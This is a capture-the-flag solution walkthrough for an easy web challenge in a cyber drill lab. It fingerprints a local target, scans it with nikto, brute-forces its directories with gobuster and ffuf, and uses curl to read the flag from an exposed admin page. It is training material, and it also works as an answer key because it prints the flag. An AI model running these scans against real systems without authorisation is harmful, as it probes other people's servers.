# Solution — 03-web / easy

**Given to you:** `problem/03-web/easy/` → `problem.md`, `app.py`, `start-site.sh`

### Step 1 — Copy the provided files into the lab working area

**Command**
```bash
cd /home/azureuser/hackathon-national-cyber-drill-2026
mkdir -p lab/workspace/web-easy
cp problem/03-web/easy/app.py lab/workspace/web-easy/
```

### Step 2 — Start the lab and open TWO shells inside it

**Command (Shell A — runs the target, leave it running)**
```bash
./lab/lab.sh up
./lab/lab.sh shell
cd ~/workspace/web-easy
python3 app.py
```

**Command (Shell B — the attack shell)**
```bash
./lab/lab.sh shell
```

### Step 3 — Fingerprint the web stack (whatweb)

**Command**
```bash
whatweb http://127.0.0.1:5000/
```

**Expected output**
```
http://127.0.0.1:5000/ [200 OK] HTML5, HTTPServer[Werkzeug/3.1.9 Python/..., AcmeHTTP/2.4.7],
Title[Acme Intranet Portal], Werkzeug[3.1.9], X-Powered-By[AcmeFramework/1.2]
```

### Step 4 — Scan the server for notable items (nikto)

**Command**
```bash
nikto -host http://127.0.0.1:5000 -maxtime 30
```

**Expected output**
```
+ Server: Werkzeug/3.1.9 Python/...
+ /: Retrieved x-powered-by header: AcmeFramework/1.2.
+ /robots.txt: contains 1 entry which should be manually viewed.
```

### Step 5 — Brute-force hidden directories (gobuster)

**Command**
```bash
gobuster dir -u http://127.0.0.1:5000 \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt -t 30
```

**Expected output**
```
/admin                (Status: 200) [Size: 195]
/robots.txt           (Status: 200) [Size: 34]
/uploads              (Status: 308) [--> http://127.0.0.1:5000/uploads/]
```

### Step 6 — (Alternative) Same discovery with ffuf

**Command**
```bash
ffuf -u http://127.0.0.1:5000/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200
```

**Expected output**
```
admin                   [Status: 200, Size: 195, ...]
```

### Step 7 — Read the admin console and grab the flag (curl)

**Command**
```bash
curl -s http://127.0.0.1:5000/admin | grep -oE 'NCD2026\{[^}]+\}'
```

**Expected output**
```
NCD2026{d1r_brut3_f0und_th3_4dm1n}
```
(`httpx http://127.0.0.1:5000/admin` fetches the same page.)

### Step 8 — Stop the target

Back in Shell A, press `Ctrl-C`.

### Flag

```
NCD2026{d1r_brut3_f0und_th3_4dm1n}
```
